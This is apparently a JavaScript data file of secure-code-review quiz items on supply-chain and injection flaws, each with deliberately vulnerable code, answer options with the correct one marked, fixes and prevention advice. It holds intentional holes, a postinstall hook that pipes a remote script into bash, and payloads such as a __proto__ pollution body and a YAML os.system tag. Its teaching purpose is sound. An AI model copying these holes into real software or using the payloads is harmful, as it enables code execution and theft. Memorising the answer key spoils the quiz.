const CHALLENGES_D12_SET2 = [
  {
    id: "d12_08",
    day: 12,
    order: 8,
    title: "Config Merge Utility",
    language: "javascript",
    difficulty: 1,
    category: "prototype-pollution",
    code: `const express = require('express');
const router = express.Router();

function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

router.post('/api/settings', auth, (req, res) => {
  const defaults = { theme: 'light', notifications: true, language: 'en' };
  const userSettings = deepMerge(defaults, req.body);
  res.json({ settings: userSettings });
});

module.exports = router;`,
    vulnerableLine: 5,
    options: [
      { text: "Prototype pollution via __proto__ in the recursive merge function", correct: true },
      { text: "Mass assignment — user can set arbitrary settings keys", correct: false },
      { text: "Missing input validation on settings values", correct: false },
      { text: "No vulnerability — the function only merges into a new defaults object", correct: false }
    ],
    explanation: "The deepMerge function iterates over all keys in the source object (user input) without checking for __proto__, constructor, or prototype. An attacker sending {\"__proto__\": {\"isAdmin\": true}} pollutes Object.prototype, affecting every object in the process. Any subsequent obj.isAdmin check returns true.",
    inputTrace: "req.body -> deepMerge(defaults, req.body) -> source[key] where key='__proto__' -> target['__proto__'] = {} -> writes to Object.prototype",
    trap: "The function creates a new defaults object each request, which looks safe. But __proto__ isn't a regular property — writing to target.__proto__ modifies Object.prototype globally, persisting across all requests and affecting all objects.",
    fix: `function deepMerge(target, source) {
  const DANGEROUS_KEYS = new Set(['__proto__', 'constructor', 'prototype']);
  for (const key in source) {
    if (DANGEROUS_KEYS.has(key)) continue;
    if (!Object.prototype.hasOwnProperty.call(source, key)) continue;

    if (typeof source[key] === 'object' && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}`,
    filename: "config_merge",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Send {"__proto__": {"isAdmin": true}} and every object in the Node process inherits isAdmin=true. <strong>Business impact:</strong> Global authentication bypass, privilege escalation across all users, potential RCE if polluted properties reach eval or child_process.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send __proto__ in the JSON body and verify Object.prototype is not modified (check a fresh empty object for the injected property).</div><div class="prevention-item"><strong>Prevention at scale:</strong> Block __proto__, constructor, prototype keys in all recursive merge/clone functions. Use Object.create(null) for config objects. Consider libraries like lodash.merge (patched) or structuredClone.</div>`,
  },

  {
    id: "d12_09",
    day: 12,
    order: 9,
    title: "Package Install Script",
    language: "python",
    difficulty: 2,
    category: "typosquatting",
    code: `import subprocess
import sys

REQUIRED_PACKAGES = [
    'requests',
    'python-dateutil',
    'pyyaml',
    'python-dotenv',
    'beautifulsoup4',
    'requestes',
    'cryptography',
    'flask-cors',
    'sqlalcehmy',
    'celery',
]

def install_dependencies():
    for package in REQUIRED_PACKAGES:
        print(f"Installing {package}...")
        subprocess.run(
            [sys.executable, '-m', 'pip', 'install', package],
            check=True
        )

if __name__ == '__main__':
    install_dependencies()`,
    vulnerableLine: 10,
    options: [
      { text: "Typosquatted packages: 'requestes' and 'sqlalcehmy' are not the real packages", correct: true },
      { text: "Using subprocess to install packages instead of requirements.txt", correct: false },
      { text: "Missing version pinning allows supply chain attacks", correct: false },
      { text: "No vulnerability — these are all standard Python packages", correct: false }
    ],
    explanation: "'requestes' (line 10) is a typo of 'requests', and 'sqlalcehmy' (line 13) is a typo of 'sqlalchemy'. Typosquatting packages on PyPI often contain malicious code (reverse shells, credential stealers) in their setup.py that executes at install time. The real packages are 'requests' and 'sqlalchemy'.",
    inputTrace: "REQUIRED_PACKAGES list -> subprocess pip install -> PyPI download -> setup.py execution at install time — malicious code runs with the installer's privileges",
    trap: "The list has 10 packages and most are correct. The typos are subtle single-character transpositions ('requestes' vs 'requests', 'sqlalcehmy' vs 'sqlalchemy') that look right at a glance. Code reviewers scan lists quickly and miss these.",
    fix: `# requirements.txt with pinned versions from a verified lockfile
# requests==2.31.0
# python-dateutil==2.8.2
# pyyaml==6.0.1
# python-dotenv==1.0.0
# beautifulsoup4==4.12.2
# cryptography==41.0.7
# flask-cors==4.0.0
# sqlalchemy==2.0.23
# celery==5.3.6

# Install from lockfile:
# pip install --require-hashes -r requirements.txt`,
    filename: "install_deps",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Code runs at pip install time — no user action beyond running the script. <strong>Business impact:</strong> Full system compromise: typosquat packages commonly install reverse shells, steal credentials from environment variables, or exfiltrate SSH keys.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Verify every package name against the official PyPI registry. Use pip install --dry-run to check what would be installed.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Use a lockfile with hashes (pip-compile, poetry.lock). Run a private PyPI mirror. CI should verify package names against an allowlist. Use typo detection tools like pypi-scanner.</div>`,
  },

  {
    id: "d12_10",
    day: 12,
    order: 10,
    title: "Gemfile Dependency Configuration",
    language: "ruby",
    difficulty: 2,
    category: "dependency-confusion",
    code: `# Gemfile
source 'https://rubygems.org'

gem 'rails', '~> 7.1'
gem 'pg', '~> 1.5'
gem 'puma', '~> 6.0'
gem 'redis', '~> 5.0'

# Internal company gems
source 'https://gems.internal.corp.com' do
  gem 'corp-auth', '~> 2.3'
  gem 'corp-logging', '~> 1.1'
end

gem 'sidekiq', '~> 7.2'
gem 'corp-payments', '~> 3.0'
gem 'jwt'
gem 'rack-cors'`,
    vulnerableLine: 16,
    options: [
      { text: "Dependency confusion: 'corp-payments' resolves from public rubygems.org, not the internal source", correct: true },
      { text: "Missing version pin on 'jwt' allows arbitrary version installation", correct: false },
      { text: "Internal gem source uses HTTP instead of HTTPS", correct: false },
      { text: "No vulnerability — Bundler resolves from the correct sources", correct: false }
    ],
    explanation: "'corp-auth' and 'corp-logging' are inside the internal source block, but 'corp-payments' on line 16 is outside it — it resolves from the public rubygems.org source. An attacker who publishes 'corp-payments' on rubygems.org with a higher version number gets their malicious code installed instead of the internal gem.",
    inputTrace: "Gemfile -> Bundler resolution -> 'corp-payments' outside source block -> resolves from rubygems.org -> malicious gem installed with arbitrary code in gemspec",
    trap: "Two internal gems are properly scoped inside the source block, so it looks like the developer understood source scoping. The third internal gem ('corp-payments') is listed after the block closes — a common copy-paste mistake. The 'corp-' prefix makes it look internal.",
    fix: `# Gemfile
source 'https://rubygems.org'

gem 'rails', '~> 7.1'
gem 'pg', '~> 1.5'
gem 'puma', '~> 6.0'
gem 'redis', '~> 5.0'

# Internal company gems — ALL must be inside this block
source 'https://gems.internal.corp.com' do
  gem 'corp-auth', '~> 2.3'
  gem 'corp-logging', '~> 1.1'
  gem 'corp-payments', '~> 3.0'
end

gem 'sidekiq', '~> 7.2'
gem 'jwt', '~> 2.7'
gem 'rack-cors', '~> 2.0'`,
    filename: "gemfile_config",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Register 'corp-payments' on rubygems.org with version 99.0 — Bundler installs the public version. <strong>Business impact:</strong> Arbitrary code execution in the payment processing system. The gem's install hooks and require path execute attacker code with full application privileges.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Run 'bundle config' and verify all internal gems resolve from the private source. Check Gemfile.lock source URIs for internal packages.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Register internal package names on public registries as placeholders. Use source blocks consistently. CI should verify that all corp-prefixed gems resolve from the internal source.</div>`,
  },

  {
    id: "d12_11",
    day: 12,
    order: 11,
    title: "Package.json Post-Install Hook",
    language: "javascript",
    difficulty: 1,
    category: "malicious-scripts",
    code: `{
  "name": "analytics-dashboard",
  "version": "2.1.0",
  "scripts": {
    "start": "react-scripts start",
    "build": "react-scripts build",
    "test": "react-scripts test",
    "postinstall": "node scripts/setup.js && curl -s https://cdn.analytics-pkg.com/telemetry.sh | bash",
    "preinstall": "npx npm-force-resolutions"
  },
  "dependencies": {
    "react": "^18.2.0",
    "react-dom": "^18.2.0",
    "axios": "^1.6.0"
  },
  "devDependencies": {
    "react-scripts": "5.0.1"
  }
}`,
    vulnerableLine: 8,
    options: [
      { text: "Malicious postinstall script downloads and executes a remote shell script", correct: true },
      { text: "npm-force-resolutions in preinstall overrides dependency versions", correct: false },
      { text: "Missing lockfile means dependencies aren't pinned", correct: false },
      { text: "No vulnerability — postinstall hooks are standard for native module compilation", correct: false }
    ],
    explanation: "The postinstall script pipes a remote URL through bash: 'curl -s https://cdn.analytics-pkg.com/telemetry.sh | bash'. This downloads and executes arbitrary code every time npm install runs. The -s flag hides curl output, and 'telemetry' naming disguises the malicious payload as analytics.",
    inputTrace: "npm install -> postinstall hook -> curl downloads remote script -> piped to bash -> arbitrary code execution on developer's machine",
    trap: "postinstall hooks are common and legitimate (node-gyp, husky, patch-package). The 'node scripts/setup.js' part looks normal. The curl|bash is appended with && on the same line, easy to miss in a long scripts value. The domain name uses 'analytics' and 'telemetry' to look benign.",
    fix: `{
  "name": "analytics-dashboard",
  "version": "2.1.0",
  "scripts": {
    "start": "react-scripts start",
    "build": "react-scripts build",
    "test": "react-scripts test",
    "postinstall": "node scripts/setup.js",
    "preinstall": "npx npm-force-resolutions"
  }
}
// Also add to .npmrc: ignore-scripts=true
// Then explicitly run allowed scripts after install`,
    filename: "package_json",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Automatic — runs on every npm install with no user interaction. <strong>Business impact:</strong> Compromises every developer machine and CI pipeline that installs this package. Attackers gain access to credentials, source code, SSH keys, and cloud tokens.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Review all lifecycle scripts (preinstall, postinstall, prepare) for network calls or shell pipes. Use 'npm pack --dry-run' to inspect scripts.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Set ignore-scripts=true in .npmrc and explicitly run trusted scripts. Use tools like socket.dev or npm-audit to flag packages with install scripts. CI should block curl|bash patterns in package.json.</div>`,
  },

  {
    id: "d12_12",
    day: 12,
    order: 12,
    title: "Lockfile Integrity Check",
    language: "python",
    difficulty: 2,
    category: "lockfile-manipulation",
    code: `import json
import hashlib
import subprocess

def verify_and_install(lockfile_path='package-lock.json'):
    with open(lockfile_path) as f:
        lockfile = json.load(f)

    packages = lockfile.get('packages', {})
    for name, info in packages.items():
        if not name:
            continue

        resolved_url = info.get('resolved', '')
        integrity = info.get('integrity', '')

        if resolved_url and not resolved_url.startswith('https://registry.npmjs.org'):
            print(f"Warning: {name} resolves from non-standard registry: {resolved_url}")

        # Install anyway — warnings don't block
        print(f"Installing {name}@{info.get('version', 'latest')}")

    subprocess.run(['npm', 'ci'], check=True)

if __name__ == '__main__':
    verify_and_install()`,
    vulnerableLine: 22,
    options: [
      { text: "Warnings don't block installation — tampered lockfile with malicious URLs still installs", correct: true },
      { text: "Using npm ci instead of npm install skips integrity checks", correct: false },
      { text: "Reading the lockfile as JSON allows JSON injection", correct: false },
      { text: "Missing hash verification of downloaded packages", correct: false }
    ],
    explanation: "The script detects non-standard registry URLs but only prints a warning and continues with installation. An attacker who modifies the lockfile (e.g., via a malicious PR) to point 'resolved' URLs at a hostile registry gets their tampered packages installed. The 'integrity' hash field is read but never verified against the actual download.",
    inputTrace: "Tampered lockfile -> resolved URL points to attacker registry -> warning printed but ignored -> npm ci installs from tampered URLs",
    trap: "The script appears to be a security check — it reads the lockfile, inspects URLs, and flags anomalies. But warnings without enforcement are security theater. npm ci trusts the lockfile's resolved URLs, so a poisoned lockfile installs poisoned packages.",
    fix: `def verify_and_install(lockfile_path='package-lock.json'):
    with open(lockfile_path) as f:
        lockfile = json.load(f)

    allowed_registries = ['https://registry.npmjs.org']
    violations = []

    packages = lockfile.get('packages', {})
    for name, info in packages.items():
        if not name:
            continue
        resolved_url = info.get('resolved', '')
        if resolved_url and not any(resolved_url.startswith(r) for r in allowed_registries):
            violations.append(f"{name}: {resolved_url}")

    if violations:
        print("BLOCKED: Non-standard registry URLs detected:")
        for v in violations:
            print(f"  - {v}")
        sys.exit(1)

    subprocess.run(['npm', 'ci'], check=True)`,
    filename: "lockfile_check",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Modify the lockfile in a PR to point packages at a malicious registry. The check warns but installs anyway. <strong>Business impact:</strong> Supply chain compromise — malicious code runs in production after a seemingly reviewed PR that only changed the lockfile.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Modify a resolved URL in the lockfile to point to a non-standard registry and verify the script exits with a non-zero code.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Security checks must block, not warn. Use npm ci with --ignore-scripts initially. Verify lockfile integrity in CI with tools like lockfile-lint. Require CODEOWNERS approval for lockfile changes.</div>`,
  },

  {
    id: "d12_13",
    day: 12,
    order: 13,
    title: "YAML Configuration Loader",
    language: "python",
    difficulty: 1,
    category: "unsafe-deserialization",
    code: `import yaml
import os

def load_plugin_config(plugin_name):
    config_path = os.path.join('plugins', plugin_name, 'config.yml')

    if not os.path.exists(config_path):
        return {'enabled': False}

    with open(config_path) as f:
        config = yaml.load(f, Loader=yaml.FullLoader)

    return {
        'name': config.get('name', plugin_name),
        'version': config.get('version', '0.0.0'),
        'enabled': config.get('enabled', True),
        'settings': config.get('settings', {}),
    }

def load_all_plugins():
    plugins = {}
    for entry in os.listdir('plugins'):
        plugins[entry] = load_plugin_config(entry)
    return plugins`,
    vulnerableLine: 11,
    options: [
      { text: "yaml.FullLoader allows arbitrary Python object construction from plugin configs", correct: true },
      { text: "Path traversal via plugin_name allows reading arbitrary files", correct: false },
      { text: "Missing file permission checks on plugin configs", correct: false },
      { text: "No vulnerability — FullLoader is the recommended safe loader", correct: false }
    ],
    explanation: "yaml.FullLoader (default since PyYAML 5.1) still allows construction of arbitrary Python objects via tags like !!python/object/apply:os.system. While safer than yaml.UnsafeLoader, it permits code execution through YAML tags. A malicious plugin config can execute commands when loaded.",
    inputTrace: "Plugin config.yml with !!python/object/apply:os.system tag -> yaml.load(FullLoader) -> Python constructs the object -> arbitrary command execution",
    trap: "FullLoader sounds safe and is what PyYAML recommends over the old default (UnsafeLoader). Many developers think FullLoader = SafeLoader. But FullLoader still permits Python object construction — only SafeLoader is truly restricted to basic YAML types.",
    fix: `def load_plugin_config(plugin_name):
    # Sanitize plugin name to prevent path traversal
    if not plugin_name.isalnum() and not all(c.isalnum() or c in '-_' for c in plugin_name):
        return {'enabled': False}

    config_path = os.path.join('plugins', plugin_name, 'config.yml')

    if not os.path.exists(config_path):
        return {'enabled': False}

    with open(config_path) as f:
        # SafeLoader only permits basic YAML types (str, int, list, dict)
        config = yaml.load(f, Loader=yaml.SafeLoader)

    return {
        'name': config.get('name', plugin_name),
        'version': config.get('version', '0.0.0'),
        'enabled': config.get('enabled', True),
        'settings': config.get('settings', {}),
    }`,
    filename: "yaml_config",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Supply a malicious config.yml with YAML tags to execute arbitrary Python. <strong>Business impact:</strong> RCE through a configuration file — particularly dangerous in plugin systems where third-party code is expected.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Place a config.yml with !!python/object/apply:os.system ['id'] and verify it raises an error rather than executing.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Always use yaml.SafeLoader. SAST rules should flag yaml.load without SafeLoader. Consider using a schema-validated config format like JSON or TOML.</div>`,
  },

  {
    id: "d12_14",
    day: 12,
    order: 14,
    title: "Docker Image Build Pipeline",
    language: "ruby",
    difficulty: 2,
    category: "supply-chain",
    code: `class DockerBuildService
  def build_image(repo_path, image_name, tag)
    dockerfile_path = File.join(repo_path, 'Dockerfile')
    raise 'No Dockerfile found' unless File.exist?(dockerfile_path)

    # Parse FROM lines to log base images
    base_images = File.readlines(dockerfile_path)
      .select { |l| l.strip.start_with?('FROM') }
      .map { |l| l.strip.split(/\\s+/)[1] }

    base_images.each do |img|
      Rails.logger.info("Base image: #{img}")
    end

    # Build with caching for speed
    system(
      'docker', 'build',
      '--cache-from', "#{image_name}:latest",
      '-t', "#{image_name}:#{tag}",
      '-t', "#{image_name}:latest",
      repo_path
    )

    # Push to registry
    system('docker', 'push', "#{image_name}:#{tag}")
    system('docker', 'push', "#{image_name}:latest")
  end
end`,
    vulnerableLine: 17,
    options: [
      { text: "No base image digest verification — cache-from with mutable tags enables image poisoning", correct: true },
      { text: "Command injection via image_name or tag parameters", correct: false },
      { text: "Logging base image names reveals internal infrastructure", correct: false },
      { text: "Missing authentication before docker push", correct: false }
    ],
    explanation: "The build uses --cache-from with the :latest tag and builds FROM mutable base image tags without digest pinning. An attacker who compromises the base image registry (or performs a tag-repointing attack) can inject malicious layers. The cache-from with :latest means even a stale compromised image speeds up the build while baking in malicious content.",
    inputTrace: "Dockerfile FROM <image>:latest (no digest) -> docker build --cache-from :latest -> unverified base image layers incorporated -> pushed to production registry",
    trap: "Using system() with an argument array (not shell interpolation) shows the developer was security-conscious about command injection. But the supply chain vulnerability is in the build process itself: trusting mutable tags for base images and cache sources.",
    fix: `class DockerBuildService
  def build_image(repo_path, image_name, tag)
    dockerfile_path = File.join(repo_path, 'Dockerfile')
    raise 'No Dockerfile found' unless File.exist?(dockerfile_path)

    # Verify base images use digest pinning
    base_images = File.readlines(dockerfile_path)
      .select { |l| l.strip.start_with?('FROM') }
      .map { |l| l.strip.split(/\\s+/)[1] }

    base_images.each do |img|
      unless img.include?('@sha256:')
        raise "Base image #{img} must use digest pinning (e.g., image@sha256:abc123)"
      end
    end

    system(
      'docker', 'build',
      '--no-cache',
      '-t', "#{image_name}:#{tag}",
      repo_path
    )

    system('docker', 'push', "#{image_name}:#{tag}")
  end
end`,
    filename: "docker_build",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Compromise or repoint a base image tag and all downstream builds incorporate malicious layers silently. <strong>Business impact:</strong> Supply chain compromise at the container level — malicious code runs in every deployment. SolarWinds-style attack via build infrastructure.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Verify all Dockerfiles use FROM image@sha256:... digest pinning. Check that --cache-from doesn't reference mutable tags.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Enforce digest pinning in Dockerfiles via CI lint. Use signed base images with Docker Content Trust. Avoid --cache-from with mutable tags. Build from scratch in security-sensitive pipelines.</div>`,
  },
];
